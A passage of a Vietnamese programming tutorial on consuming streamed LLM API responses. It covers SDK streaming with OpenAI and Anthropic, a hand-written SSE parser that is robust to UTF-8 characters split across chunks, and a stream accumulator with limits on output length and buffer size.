      <li><em>Mức thấp (low-level):</em> <code>await an.messages.create({ ..., stream: true })</code> cho phép bạn dùng <code>for await (const ev of stream)</code> đọc từng sự kiện vòng đời (<code>message_start</code>, <code>content_block_delta</code>, <code>message_delta</code>, <code>message_stop</code>). Có một điểm rất hay bạn sẽ thấy ngay ở Demo 2: SDK tự lọc bỏ các khung <code>ping</code> giữ kết nối ở tầng dưới, nên vòng lặp của bạn chỉ nhận đúng các sự kiện dữ liệu sạch!</li>
      <li><em>Mức cao (high-level helper):</em> <code>an.messages.stream({ ... })</code> trả về đối tượng <code>MessageStream</code>; bạn gắn <code>.on('text', (delta) =&gt; ...)</code> để đẩy chữ ra ngay lập tức, và gọi <code>await stream.finalMessage()</code> để SDK tự ghép sẵn cả đối tượng <code>Message</code> hoàn chỉnh (gồm cả <code>input_tokens</code> lẫn <code>output_tokens</code> đã gộp).</li>
    </ul>
  </li>
</ul>

<h4>Demo 2 — Chạy thử cả ba cách đọc stream bằng SDK trên cùng một câu trả lời LabFlow</h4>
<p>Chạy <code>chay/llm-3-2-stream-api/02-doc-stream-bang-sdk.mjs</code> để so trực tiếp (1A) OpenAI quên <code>include_usage</code>, (1B) OpenAI có <code>include_usage: true</code>, (2) Anthropic mức thấp <code>for await</code>, và (3) Anthropic mức cao <code>messages.stream()</code> + <code>finalMessage()</code>:</p>
<pre><code class="language-javascript">// chay/llm-3-2-stream-api/02-doc-stream-bang-sdk.mjs
// Demo 2: Đọc response dạng stream bằng SDK chính thức:
//   (1) openai SDK: for await từng ChatCompletionChunk (so có vs không có include_usage)
//   (2) @anthropic-ai/sdk mức thấp: for await từng MessageStreamEvent
//   (3) @anthropic-ai/sdk mức cao: messages.stream() + .on('text') + finalMessage()
import OpenAI from 'openai';
import Anthropic from '@anthropic-ai/sdk';
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const timer = setTimeout(() =&gt; process.exit(1), 15000);
timer.unref();

const REPLY = 'Phòng B201 hỗ trợ 30 sinh viên và có sẵn 15 bộ kit ESP32.';

const srv = await batLlmGia({
  port: 18932,
  kichBan: {
    treMs: 5,
    traLoi: () =&gt; REPLY,
  },
});

const oa = new OpenAI({ baseURL: srv.baseURLOpenAI, apiKey: 'sk-demo', maxRetries: 0 });
const an = new Anthropic({ baseURL: srv.baseURLAnthropic, apiKey: 'sk-demo', maxRetries: 0 });

try {
  // 1A. OpenAI KHÔNG gửi stream_options.include_usage (bẫy rất hay gặp!)
  let oaNoUsageText = '';
  let oaNoUsageSeen = null;
  const s1a = await oa.chat.completions.create({
    model: 'MODEL_CHAT',
    stream: true,
    messages: [{ role: 'user', content: 'Thông tin phòng B201?' }],
  });
  for await (const chunk of s1a) {
    oaNoUsageText += chunk.choices[0]?.delta?.content ?? '';
    if (chunk.usage) oaNoUsageSeen = chunk.usage;
  }
  console.log('1A. OpenAI (KHONG include_usage):');
  console.log(&#96;    text="&#36;{oaNoUsageText}" | usage=&#36;{JSON.stringify(oaNoUsageSeen)}&#96;);

  // 1B. OpenAI CÓ gửi stream_options: { include_usage: true }
  let oaText = '';
  let oaChunks = 0;
  let oaFinish = null;
  let oaUsage = null;
  const s1b = await oa.chat.completions.create({
    model: 'MODEL_CHAT',
    stream: true,
    stream_options: { include_usage: true },
    messages: [{ role: 'user', content: 'Thông tin phòng B201?' }],
  });
  for await (const chunk of s1b) {
    const choice = chunk.choices[0]; // Lưu ý: undefined ở chunk cuối chỉ mang usage!
    if (choice?.delta?.content) {
      oaText += choice.delta.content;
      oaChunks++;
    }
    if (choice?.finish_reason) oaFinish = choice.finish_reason;
    if (chunk.usage) oaUsage = chunk.usage;
  }
  console.log('1B. OpenAI (CO include_usage: true):');
  console.log(
    &#96;    textChunks=&#36;{oaChunks} | finish_reason=&#36;{oaFinish} | usage(in/out/total)=&#36;{oaUsage?.prompt_tokens}/&#36;{oaUsage?.completion_tokens}/&#36;{oaUsage?.total_tokens}&#96;
  );
  console.log(&#96;    text="&#36;{oaText}"&#96;);

  // 2. Anthropic mức thấp: messages.create({ stream: true })
  let anLowText = '';
  let anInputTokens = 0;
  let anOutputTokens = 0;
  let anStopReason = null;
  const eventTypes = [];
  const s2 = await an.messages.create({
    model: 'MODEL_CHAT',
    max_tokens: 120,
    stream: true,
    messages: [{ role: 'user', content: 'Thông tin phòng B201?' }],
  });
  for await (const ev of s2) {
    eventTypes.push(ev.type);
    if (ev.type === 'message_start') {
      anInputTokens = ev.message.usage.input_tokens;
    } else if (ev.type === 'content_block_delta' &amp;&amp; ev.delta.type === 'text_delta') {
      anLowText += ev.delta.text;
    } else if (ev.type === 'message_delta') {
      anStopReason = ev.delta.stop_reason;
      anOutputTokens = ev.usage.output_tokens;
    }
  }
  console.log('2.  Anthropic low-level (messages.create({ stream: true })):');
  console.log(&#96;    events(&#36;{eventTypes.length}): &#36;{[...new Set(eventTypes)].join(' -&gt; ')}&#96;);
  console.log(
    &#96;    stop_reason=&#36;{anStopReason} | usage(in/out)=&#36;{anInputTokens}/&#36;{anOutputTokens} | matchOpenAI=&#36;{anLowText === oaText}&#96;
  );

  // 3. Anthropic mức cao: messages.stream() + .on('text') + finalMessage()
  let liveDeltaCount = 0;
  const s3 = an.messages.stream({
    model: 'MODEL_CHAT',
    max_tokens: 120,
    messages: [{ role: 'user', content: 'Thông tin phòng B201?' }],
  });
  s3.on('text', () =&gt; {
    liveDeltaCount++;
  });
  const finalMsg = await s3.finalMessage();
  const assembled = finalMsg.content
    .filter((b) =&gt; b.type === 'text')
    .map((b) =&gt; b.text)
    .join('');
  console.log('3.  Anthropic high-level (messages.stream() + finalMessage()):');
  console.log(
    &#96;    liveTextCallbacks=&#36;{liveDeltaCount} | stop_reason=&#36;{finalMsg.stop_reason} | usage(in/out)=&#36;{finalMsg.usage.input_tokens}/&#36;{finalMsg.usage.output_tokens}&#96;
  );
  console.log(&#96;    finalMessageText="&#36;{assembled}"&#96;);
} finally {
  await srv.dong();
}</code></pre>
<div class="out">1A. OpenAI (KHONG include_usage):
    text="Phòng B201 hỗ trợ 30 sinh viên và có sẵn 15 bộ kit ESP32." | usage=null
1B. OpenAI (CO include_usage: true):
    textChunks=14 | finish_reason=stop | usage(in/out/total)=6/15/21
    text="Phòng B201 hỗ trợ 30 sinh viên và có sẵn 15 bộ kit ESP32."
2.  Anthropic low-level (messages.create({ stream: true })):
    events(19): message_start -&gt; content_block_start -&gt; content_block_delta -&gt; content_block_stop -&gt; message_delta -&gt; message_stop
    stop_reason=end_turn | usage(in/out)=6/15 | matchOpenAI=true
3.  Anthropic high-level (messages.stream() + finalMessage()):
    liveTextCallbacks=14 | stop_reason=end_turn | usage(in/out)=6/15
    finalMessageText="Phòng B201 hỗ trợ 30 sinh viên và có sẵn 15 bộ kit ESP32."</div>

<p>So kỹ hai dòng <code>1A</code> và <code>1B</code>: chỉ thiếu đúng tuỳ chọn <code>stream_options: { include_usage: true }</code> mà <code>usage</code> tụt từ <code>6/15/21</code> về <code>null</code>! Cũng hãy để ý ở mục <code>2</code>: máy chủ giả vẫn gửi khung <code>ping</code> trên dây mạng (như ta vừa thấy ở Demo 1), nhưng <code>@anthropic-ai/sdk</code> đã tự lọc <code>ping</code> bên trong nên vòng <code>for await</code> chỉ nhận đúng 19 sự kiện sạch.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Mất trắng (hoặc mất một nửa) số token ghi sổ chi phí khi chuyển từ không stream sang stream.</strong> Có hai lỗi tính tiền âm thầm cực hay xảy ra ngay hôm đầu nhóm bật streaming: (1) trên cổng tương thích OpenAI, quên <code>stream_options: { include_usage: true }</code> làm <code>usage</code> luôn là <code>null</code> — sổ chi phí theo ngày (<a href="/courses/llm-apps/learn?lessonSlug=llm-6-2-uoc-luong-chi-phi">Bài 6.2</a>) báo 0 token trong khi hoá đơn nhà cung cấp vẫn nhảy đều; (2) trên Anthropic mức thấp, chỉ đọc <code>message_delta.usage</code> thì có <code>output_tokens</code> nhưng mất sạch <code>input_tokens</code> vốn nằm ở <code>message_start.message.usage</code>! Hãy gộp cả hai event hoặc dùng <code>messages.stream()</code> + <code>finalMessage()</code>.</p></div>

<h3>3. Tự tay viết bộ phân tích (parser) SSE trên fetch trần — và hai cái bẫy cắt gói mạng giết chữ tiếng Việt</h3>
<p>Dù ở backend Express bạn thường dùng SDK cho nhanh, bạn vẫn cần biết cách tự viết bộ đọc SSE trên <code>fetch</code> + <code>ReadableStream</code> (luồng đọc từng mảng byte). Vì ba tình huống gặp hoài khi đi làm: (1) bạn gọi cổng LLM tuỳ biến bằng <code>fetch</code> trần không cài SDK (<a href="/courses/llm-apps/learn?lessonSlug=llm-1-4-sdk-vs-http">Bài 1.4</a>); (2) ở frontend React bạn phải tự đọc SSE từ backend qua <code>fetch</code> vì <code>EventSource</code> có sẵn của trình duyệt chỉ gọi được <code>GET</code>, không gửi được thân JSON bằng <code>POST</code> hay header <code>Authorization</code> (bạn sẽ thực hành ở <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Bài 3.3</a> và <a href="/courses/llm-apps/learn?lessonSlug=llm-8-2-frontend-stream">Bài 8.2</a>); và (3) khi cổng gặp sự cố trên production, bạn cần đọc được byte thô để chẩn đoán.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/nodejs/learn?lessonSlug=nodejs-3-3-stream">Node.js 3.3 — Stream: thí nghiệm với file 348 MB</a> (và đọc thêm ở <a href="/courses/networking-for-developers/learn?lessonSlug=netdev-9-1-polling-sse">Networking 9.1 — Polling, long polling và SSE</a>): stream giao dữ liệu theo từng mẩu byte tuỳ ý thay vì nạp cả tệp. Ở đây ta đi sâu vào <strong>hai cái bẫy ranh giới chunk</strong> chuyên làm hỏng luồng SSE LLM bằng tiếng Việt khi lập trình viên viết vòng <code>reader.read()</code> ngây thơ.</p></div>

<p>Hãy tưởng tượng có người đọc công thức nấu ăn tiếng Việt qua bộ đàm, nhưng bộ đàm bị cắt sóng đúng cứ mỗi 7 byte. Trong bảng mã UTF-8, mỗi chữ tiếng Việt có dấu như <code>ồ</code>, <code>ỗ</code>, <code>ợ</code> chiếm tới <strong>3 byte</strong>! Gói tin TCP dưới tầng mạng không hề biết chữ tiếng Việt hay ngoặc nhọn JSON là gì — nó cắt đúng chỗ bộ đệm mạng đầy:</p>
<ul>
  <li><strong>Bẫy A — Chữ tiếng Việt nhiều byte bị chém đôi giữa hai chunk:</strong> Nếu byte 1 của chữ <code>ồ</code> nằm ở cuối chunk TCP số 4, còn byte 2–3 nằm ở đầu chunk số 5, mà bạn gọi <code>decoder.decode(value)</code> <em>thiếu</em> <code>{ stream: true }</code>, thì <code>TextDecoder</code> lập tức bỏ cuộc với byte lẻ kia và biến nó thành ký tự lỗi thay thế (<code>U+FFFD</code>). Truyền <code>decoder.decode(value, { stream: true })</code> bảo <code>TextDecoder</code> giữ tạm các byte chưa đủ chữ đó lại chờ chunk tiếp theo ghép cho trọn vẹn!</li>
  <li><strong>Bẫy B — Một khung SSE / chuỗi JSON bị cắt làm đôi (hoặc dồn nhiều khung vào một chunk):</strong> Một lần <code>reader.read()</code> có thể chỉ chứa <em>nửa dòng</em> <code>data: {...}</code>, hoặc dồn 5 khung SSE liền nhau, hoặc dùng ký tự xuống dòng kiểu Windows <code>&#92;r&#92;n&#92;r&#92;n</code> thay vì <code>&#92;n&#92;n</code>. Không bao giờ <code>JSON.parse()</code> trực tiếp trên từng chunk mạng — luôn cộng chuỗi đã giải mã vào một biến <code>buffer</code> giữ trạng thái, chuẩn hoá <code>&#92;r&#92;n</code> → <code>&#92;n</code>, chỉ cắt lấy các khung đã kết thúc bằng <code>&#92;n&#92;n</code>, và giữ lại phần đuôi dang dở trong <code>buffer</code> cho lượt đọc kế tiếp.</li>
</ul>

<p>Mọi bộ đọc SSE chuẩn — kể cả phần ruột bên trong SDK OpenAI và Anthropic — đều chạy theo đúng 4 tầng sau:</p>
<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Tầng 1 · Kiểm HTTP &amp; Byte thô</span><span class="lz-v">Trước hết kiểm tra <code>if (!res.ok || !res.body)</code> (đọc thân JSON báo lỗi và ném ngoại lệ với <code>401</code>/<code>429</code>/<code>500</code>); sau đó mới gọi <code>res.body.getReader()</code> để nhận từng mảng <code>Uint8Array</code> theo gói TCP.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 2 · Giải mã UTF-8</span><span class="lz-v"><code>new TextDecoder('utf-8').decode(value, { stream: true })</code> giữ các chuỗi byte UTF-8 dang dở (như chữ tiếng Việt 3 byte) nối liền qua hai chunk.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 3 · Bộ đệm khung</span><span class="lz-v">Cộng dồn vào <code>buffer</code> (có trần <code>maxBufferBytes</code>), đổi <code>&#92;r&#92;n</code> → <code>&#92;n</code>, tách theo <code>&#92;n&#92;n</code>, bỏ qua dòng chú thích <code>:</code>, ghép các dòng <code>data:</code> và giữ lại phần đuôi chưa trọn khung.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 4 · JSON &amp; Hợp đồng</span><span class="lz-v">Kiểm tra dấu hiệu <code>[DONE]</code>, <code>JSON.parse()</code> trong <code>try/catch</code>, bắt khung lỗi nổ giữa luồng (<code>frame.event === 'error' || parsed.error</code>), rồi phát ra sự kiện nội bộ thống nhất (<code>text</code>, <code>tool_delta</code>, <code>usage</code>, <code>done</code>) cho ứng dụng.</span></div>
</div>

<h4>Demo 3 — Thử lửa parser ngây thơ vs parser chuẩn trên luồng tiếng Việt bị cắt vụn 7 byte/chunk</h4>
<p>Chạy <code>chay/llm-3-2-stream-api/03-tu-viet-sse-parser-va-bay-cat-goi.mjs</code>. Chương trình dựng một luồng SSE chuẩn OpenAI dài <code>1648</code> byte chứa câu tiếng Việt của LabFlow với dấu phân cách <code>&#92;r&#92;n&#92;r&#92;n</code>, cố tình chém vụn thành từng mảnh <strong>7 byte</strong> (tạo ra 236 chunk mạng!), rồi cho cả hai parser đọc cùng luồng đó:</p>
<pre><code class="language-javascript">// chay/llm-3-2-stream-api/03-tu-viet-sse-parser-va-bay-cat-goi.mjs
// Demo 3: Chứng minh 2 cái bẫy kinh điển khi tự parse SSE trên chữ tiếng Việt:
//   Bẫy A: TextDecoder.decode(chunk) THIẾU { stream: true } làm vỡ chữ UTF-8 nhiều byte thành U+FFFD
//   Bẫy B: Parse thẳng từng chunk TCP mà không có bộ đệm giữ khung làm gãy/mất dòng JSON bị cắt đôi
// Ta cố tình chém một luồng SSE chuẩn OpenAI thành từng mảnh nhỏ 7 byte!

const VIET_REPLY = 'Phòng B201 hỗ trợ mượn bộ kit ESP32 để làm đồ án SWP391.';

// Dựng mảng byte UTF-8 đúng chuẩn SSE của OpenAI
function buildSseBytes(text) {
  const words = text.match(/&#92;S+&#92;s*|&#92;s+/g) ?? [''];
  const lines = [];
  for (const w of words) {
    lines.push(
      &#96;data: &#36;{JSON.stringify({
        object: 'chat.completion.chunk',
        choices: [{ index: 0, delta: { content: w }, finish_reason: null }],
      })}&#92;r&#92;n&#92;r&#92;n&#96;
    );
  }
  lines.push(
    &#96;data: &#36;{JSON.stringify({
      object: 'chat.completion.chunk',
      choices: [{ index: 0, delta: {}, finish_reason: 'stop' }],
    })}&#92;r&#92;n&#92;r&#92;n&#96;
  );
  lines.push('data: [DONE]&#92;r&#92;n&#92;r&#92;n');
  return new TextEncoder().encode(lines.join(''));
}

// Mô phỏng mạng bị phân mảnh nặng: cắt mảng byte thành các chunk cố định N byte
function makeFragmentedStream(allBytes, sliceSize) {
  let offset = 0;
  return new ReadableStream({
    pull(controller) {
      if (offset &gt;= allBytes.length) {
        controller.close();
        return;
      }
      controller.enqueue(allBytes.slice(offset, offset + sliceSize));
      offset += sliceSize;
    },
  });
}

// Parser SAI: thiếu { stream: true } và không có bộ đệm giữ phần khung dang dở
async function naiveParseSse(stream) {
  const reader = stream.getReader();
  const decoder = new TextDecoder('utf-8');
  let text = '';
  let parseErrors = 0;
  let corruptedUtf8 = 0;

  while (true) {
    const { done, value } = await reader.read();
    if (done) break;
    const raw = decoder.decode(value); // LỖI 1: thiếu { stream: true }
    if (raw.includes('&#92;uFFFD')) corruptedUtf8++;
    for (const line of raw.split('&#92;n')) {
      // LỖI 2: ngộ nhận mỗi chunk TCP luôn chứa trọn dòng
      const trimmed = line.trim();
      if (!trimmed.startsWith('data:')) continue;
      const payload = trimmed.slice(5).trim();
      if (payload === '[DONE]') continue;
      try {
        const obj = JSON.parse(payload);
        text += obj.choices?.[0]?.delta?.content ?? '';
      } catch {
        parseErrors++;
      }
    }
  }
  return { text, parseErrors, corruptedUtf8 };
}

// Parser ĐÚNG: giải mã UTF-8 có trạng thái + bộ đệm khung hỗ trợ cả &#92;n&#92;n lẫn &#92;r&#92;n&#92;r&#92;n
async function* parseSseEvents(stream, { maxBufferBytes = 256 * 1024 } = {}) {
  const reader = stream.getReader();
  const decoder = new TextDecoder('utf-8');
  let buffer = '';

  try {
    while (true) {
      const { done, value } = await reader.read();
      if (done) {
        buffer += decoder.decode(); // xả nốt phần dư cuối của bộ giải mã
      } else {
        buffer += decoder.decode(value, { stream: true }); // giữ an toàn chữ UTF-8 nhiều byte bị cắt đôi
      }

      if (buffer.length &gt; maxBufferBytes) {
        throw new Error(&#96;SSE buffer exceeded &#36;{maxBufferBytes} chars&#96;);
      }

      // Chuẩn hoá CRLF -&gt; LF theo chuẩn WHATWG SSE để tách khung nhất quán
      buffer = buffer.replace(/&#92;r&#92;n/g, '&#92;n');

      let sepIdx;
      while ((sepIdx = buffer.indexOf('&#92;n&#92;n')) !== -1) {
        const rawFrame = buffer.slice(0, sepIdx);
        buffer = buffer.slice(sepIdx + 2);

        let eventName = 'message';
        const dataLines = [];
        for (const line of rawFrame.split('&#92;n')) {
          if (!line || line.startsWith(':')) continue; // bỏ dòng trống và chú thích SSE (: ping)
          const colon = line.indexOf(':');
          const field = colon === -1 ? line : line.slice(0, colon);
          let val = colon === -1 ? '' : line.slice(colon + 1);
          if (val.startsWith(' ')) val = val.slice(1); // bỏ đúng 1 khoảng trắng đầu theo chuẩn SSE
          if (field === 'event') eventName = val;
          else if (field === 'data') dataLines.push(val);
        }

        if (dataLines.length &gt; 0) {
          yield { event: eventName, data: dataLines.join('&#92;n') };
        }
      }

      if (done) break;
    }
  } finally {
    reader.releaseLock();
  }
}

const payloadBytes = buildSseBytes(VIET_REPLY);
const SLICE_BYTES = 7; // cố tình cắt nhỏ để chém ngang chữ tiếng Việt 3 byte và dòng JSON
const totalChunks = Math.ceil(payloadBytes.length / SLICE_BYTES);

const bad = await naiveParseSse(makeFragmentedStream(payloadBytes, SLICE_BYTES));

let goodText = '';
let goodEvents = 0;
let sawDone = false;
let finishReason = null;
for await (const frame of parseSseEvents(makeFragmentedStream(payloadBytes, SLICE_BYTES))) {
  goodEvents++;
  if (frame.data === '[DONE]') {
    sawDone = true;
    continue;
  }
  const parsed = JSON.parse(frame.data);
  if (frame.event === 'error' || parsed.error) {
    throw new Error(&#96;Mid-stream SSE error: &#36;{JSON.stringify(parsed.error ?? parsed)}&#96;);
  }
  const ch = parsed.choices?.[0];
  if (ch?.delta?.content) goodText += ch.delta.content;
  if (ch?.finish_reason) finishReason = ch.finish_reason;
}

console.log(&#96;=== KIEM THU PARSER SSE VOI GOI MANG CAT VUN &#36;{SLICE_BYTES} BYTE/CHUNK ===&#96;);
console.log(&#96;Tong payload: &#36;{payloadBytes.length} bytes -&gt; cat thanh &#36;{totalChunks} TCP chunks&#96;);
console.log(&#96;1. Parser NGAY THO (khong stream:true, khong buffer):&#96;);
console.log(&#96;   parseErrors=&#36;{bad.parseErrors} | corruptedUtf8Chunks=&#36;{bad.corruptedUtf8} | recoveredChars=&#36;{bad.text.length}/&#36;{VIET_REPLY.length}&#96;);
console.log(&#96;   text="&#36;{bad.text}"&#96;);
console.log(&#96;2. Parser CHUAN (TextDecoder stream:true + frame buffer):&#96;);
console.log(&#96;   sseEvents=&#36;{goodEvents} | finish_reason=&#36;{finishReason} | sawDone=&#36;{sawDone} | exactMatch=&#36;{goodText === VIET_REPLY}&#96;);
console.log(&#96;   text="&#36;{goodText}"&#96;);</code></pre>
<div class="out">=== KIEM THU PARSER SSE VOI GOI MANG CAT VUN 7 BYTE/CHUNK ===
Tong payload: 1648 bytes -&gt; cat thanh 236 TCP chunks
1. Parser NGAY THO (khong stream:true, khong buffer):
   parseErrors=7 | corruptedUtf8Chunks=2 | recoveredChars=0/56
   text=""
2. Parser CHUAN (TextDecoder stream:true + frame buffer):
   sseEvents=15 | finish_reason=stop | sawDone=true | exactMatch=true
   text="Phòng B201 hỗ trợ mượn bộ kit ESP32 để làm đồ án SWP391."</div>

<p>Kết quả quá rõ ràng: trên cùng một luồng <code>1648</code> byte, parser ngây thơ làm vỡ UTF-8 ở <code>2</code> chunk, dính <code>7</code> lỗi parse JSON và thu lại đúng <strong>0 trên 56 ký tự</strong>! Trong khi đó, hàm <code>parseSseEvents</code> có trạng thái (chỉ khoảng 40 dòng JavaScript sạch) khôi phục <strong>trọn vẹn 100% câu tiếng Việt</strong> với <code>exactMatch=true</code>, <code>finish_reason=stop</code> và <code>sawDone=true</code>. Chú ý thêm khối <code>finally { reader.releaseLock(); }</code> — luôn trả lại khoá đọc luồng ngay cả khi vòng lặp gặp lỗi.</p>

<div class="callout warn"><p><strong>Hai chốt bắt lỗi bắt buộc khi tự đọc SSE bằng <code>fetch</code> trần:</strong></p>
  <ol>
    <li><strong>Trước khi gọi <code>res.body.getReader()</code> (kiểm mã HTTP):</strong> Luôn viết <code>if (!res.ok || !res.body) { const errBody = await res.text(); throw new Error(&#96;HTTP &#36;{res.status}: &#36;{errBody}&#96;); }</code> trước! Khi nhà cung cấp từ chối request với <code>401</code> (sai khoá), <code>429</code> (quá tần suất) hoặc <code>500</code>, họ trả về thân <code>application/json</code> bình thường không có dòng <code>data:</code> hay dấu <code>&#92;n&#92;n</code> — nếu đẩy thẳng <code>res.body</code> vào <code>parseSseEvents</code>, vòng lặp sẽ thoát êm với <strong>0 sự kiện</strong> và không báo lỗi nào!</li>
    <li><strong>Sau khi đã nhận header <code>HTTP 200 text/event-stream</code> (lỗi nổ giữa luồng):</strong> Một khi header HTTP 200 đã gửi ra đường dây, server không đổi mã trạng thái HTTP được nữa mà báo lỗi ngay bằng khung SSE — Anthropic gửi <code>event: error</code> (ví dụ <code>{"type":"error","error":{"type":"overloaded_error",...}}</code>), còn OpenAI gửi <code>data: {"error":{...}}</code>. SDK chính thức tự bắt và ném <code>APIError</code>; khi dùng <code>fetch</code> trần, bạn bắt buộc kiểm tra <code>if (frame.event === 'error' || parsed.error) throw ...</code> ngay ở Tầng 4 như đoạn mã trên.</li>
  </ol>
</div>

<h3>4. Ghép chunk thành câu trả lời hoàn chỉnh — văn bản, mảnh gọi tool, đứt luồng giữa chừng và phòng thủ kẻ xấu</h3>
<p>Đọc được từng mảnh rồi, nhưng một sản phẩm thật như <strong>Trợ lý LabFlow</strong> phải làm hai việc song song: (1) chuyển tiếp từng mảnh chữ ra màn hình cho người dùng đọc ngay (<a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Bài 3.3</a>), và (2) <strong>ghép lại thành câu trả lời hoàn chỉnh</strong> trong bộ nhớ để lưu vào PostgreSQL làm lịch sử hội thoại (<a href="/courses/llm-apps/learn?lessonSlug=llm-1-1-cau-truc-message">Bài 1.1</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-8-3-luu-lich-su">Bài 8.3</a>), ghi sổ token thật hoặc chạy hàm tool.</p>
<p>Người mới hay tưởng ghép chunk chỉ cần một dòng <code>fullText += delta</code>. Hãy đặt 4 câu hỏi <strong>"nếu… thì sao?"</strong> để thấy vì sao cộng chuỗi đơn giản sẽ vỡ trên production:</p>
<ol>
  <li><strong>Nếu model đang stream lời gọi tool (function calling) thì sao?</strong> Khi bật tool (Chương 5, <a href="/courses/llm-apps/learn?lessonSlug=llm-5-1-tool-la-gi">Bài 5.1</a> &amp; <a href="/courses/llm-apps/learn?lessonSlug=llm-10-2-xay-dung">Bài 10.2</a>), chuỗi JSON tham số cũng bị cắt thành nhiều mảnh — ví dụ <code>{"phong"</code>, rồi <code>:"B201",</code>, rồi <code>"ca":"sa</code>, rồi <code>ng"}</code> (trường <code>input_json_delta</code> của Anthropic hoặc các phần tử trong <code>delta.tool_calls</code> của OpenAI). Bạn <strong>không thể</strong> gọi <code>JSON.parse()</code> ngay trên từng chunk! Hai quy tắc sống còn tránh lỗi ngầm: (a) luôn lấy trường <strong><code>tc.index</code></strong> (OpenAI) hoặc <strong><code>ev.index</code></strong> (Anthropic) làm khoá cho <code>Map</code> <code>toolBuffers</code> — <em>tuyệt đối không</em> gom theo vị trí mảng <code>i</code> trong <code>delta.tool_calls</code>, vì khi model gọi 2 tool trong cùng lượt thì chunk cho tool thứ hai vẫn là mảng 1 phần tử <code>[{ index: 1, function: { arguments: '...' } }]</code> (vị trí mảng là <code>0</code> nhưng khe thật là <code>tc.index === 1</code>!); và (b) ở OpenAI, <code>tc.id</code> và <code>tc.function.name</code> chỉ xuất hiện ở <em>chunk đầu tiên</em> của mỗi <code>tc.index</code>, còn các chunk tiếp theo của khe đó chỉ mang <code>tc.function.arguments</code> (tương tự, Anthropic chỉ báo <code>id</code> và <code>name</code> một lần trong <code>content_block_start</code>). Hãy gom mảnh vào <code>Map</code> rồi <code>JSON.parse()</code> một lần ở cuối luồng — và nhớ tính cả độ dài chuỗi JSON tool vào trần <code>maxChars</code> để payload tool chạy quá đà không lọt qua hàng rào bộ nhớ.</li>
  <li><strong>Nếu luồng bị đứt giữa chừng mà KHÔNG có sự kiện kết thúc thì sao?</strong> Khi cổng quá tải, proxy cắt hoặc socket TCP đóng đột ngột sau 3 chữ — không có <code>finish_reason</code>, không có <code>[DONE]</code>, không có <code>message_stop</code> — vòng <code>for await</code> kết thúc <em>êm ru mà không ném lỗi</em>! Nếu bạn không theo dõi cờ <code>sawTerminal</code> (đã thấy sự kiện kết thúc chưa), backend sẽ âm thầm lưu câu cụt <code>"Phòng B201 đang "</code> vào PostgreSQL như thể AI trả lời xong rồi, làm hỏng ngữ cảnh các lượt hỏi sau.</li>
  <li><strong>Nếu câu trả lời bị cắt do chạm trần <code>max_tokens</code> thì sao?</strong> Khi <code>finish_reason === 'length'</code> (OpenAI) hoặc <code>stop_reason === 'max_tokens'</code> (Anthropic) (<a href="/courses/llm-apps/learn?lessonSlug=llm-1-2-tham-so-quan-trong">Bài 1.2</a>), luồng kết thúc đúng giao thức nhưng nội dung bị cụt do giới hạn token. Bộ ghép cần gắn trạng thái <code>TRUNCATED_MAX_TOKENS</code> để giao diện báo người dùng hoặc hiện nút "Viết tiếp".</li>
  <li><strong>Góc kẻ xấu &amp; rủi ro vận hành — Nếu cổng độc hại hoặc model lỗi cứ stream mãi không dừng thì sao? (OWASP LLM10 — Unbounded Consumption / Tiêu thụ không giới hạn)</strong> Trên một VPS 6 GB RAM (như cuongthai.com), vòng lặp <code>fullText += delta</code> không có trần cùng bộ đệm dòng SSE không giới hạn là một <strong>cửa ngõ đốt sạch RAM tới chết tiến trình (OOM — Out of Memory, tràn bộ nhớ / Exited 137)</strong>. Trong thực tế vận hành đã từng gặp model bỏ qua hoàn toàn <code>max_tokens</code> và sinh dài gấp hàng chục lần! Vì vậy luôn đặt ba dây an toàn ngay ở phía client đọc stream: (a) trần cứng <code>maxChars</code> trên bộ ghép, vượt là gọi <code>AbortController.abort()</code> cắt kết nối ngay; (b) trần <code>maxBufferBytes</code> cho bộ đệm dòng SSE (chống trường hợp upstream đẩy hàng trăm MB không có <code>&#92;n&#92;n</code>); và (c) <strong>hết giờ chờ giữa hai mẩu (idle chunk timeout)</strong> để socket bị treo im lặng không giữ kết nối mãi mãi. Đồng thời nhớ: văn bản ghép ra từ LLM là <strong>dữ liệu không đáng tin cậy</strong> — tuyệt đối không đổ thẳng HTML/Markdown vào DOM chưa lọc (<a href="/courses/llm-apps/learn?lessonSlug=llm-7-3-loc-output">Bài 7.3</a> và <a href="/courses/nodejs/learn?lessonSlug=nodejs-9-2-xss-va-sanitize">Node.js 9.2 — XSS và lọc đầu ra</a>).</li>
</ol>

<div class="note-ct"><strong>Chuyện vận hành thật của cuongthai.com:</strong>
  <ul>
    <li><strong>Lỗi đứt luồng không có sự kiện kết thúc có thật ngoài đời:</strong> Lỗi <code>Upstream stream ended without a terminal response event</code> từng xảy ra trên cổng LLM của cuongthai.com và suýt bị ghi thành "model hỏng" — hoá ra là do có phép đo khác chạy chồng gây quá tải cổng; đo lại lúc vắng thì chạy đúng. Khi <code>StreamAccumulator</code> bắt tường minh trường hợp thiếu sự kiện kết thúc, bạn vừa chặn được câu cụt chui vào CSDL, vừa có log chuẩn để kiểm tra tải đồng thời trước khi đổ lỗi cho model.</li>
    <li><strong>Đừng chỉ tin vào <code>max_tokens</code> gửi lên upstream:</strong> Đã từng gặp một model (sau đó bị loại bỏ) không tôn trọng <code>max_tokens</code> và trả dài gấp hàng chục lần. Chốt chặn <code>maxChars</code> ngay trong tầng đọc stream là hàng rào cuối cùng bảo vệ RAM của VPS.</li>
  </ul>
</div>

<p>Hãy thiết kế <code>StreamAccumulator</code> như một máy trạng thái rõ ràng trước khi viết code:</p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">STREAMING (đang gom mảnh)</div><div class="lz-nsub">Nối delta văn bản và mảnh JSON gọi tool theo <code>index</code> (kiểm trần <code>maxChars</code> cho <em>cả hai</em>), lưu <code>input_tokens</code> ở <code>message_start</code>, đặt lại đồng hồ chờ giữa hai chunk.</div></div></div>
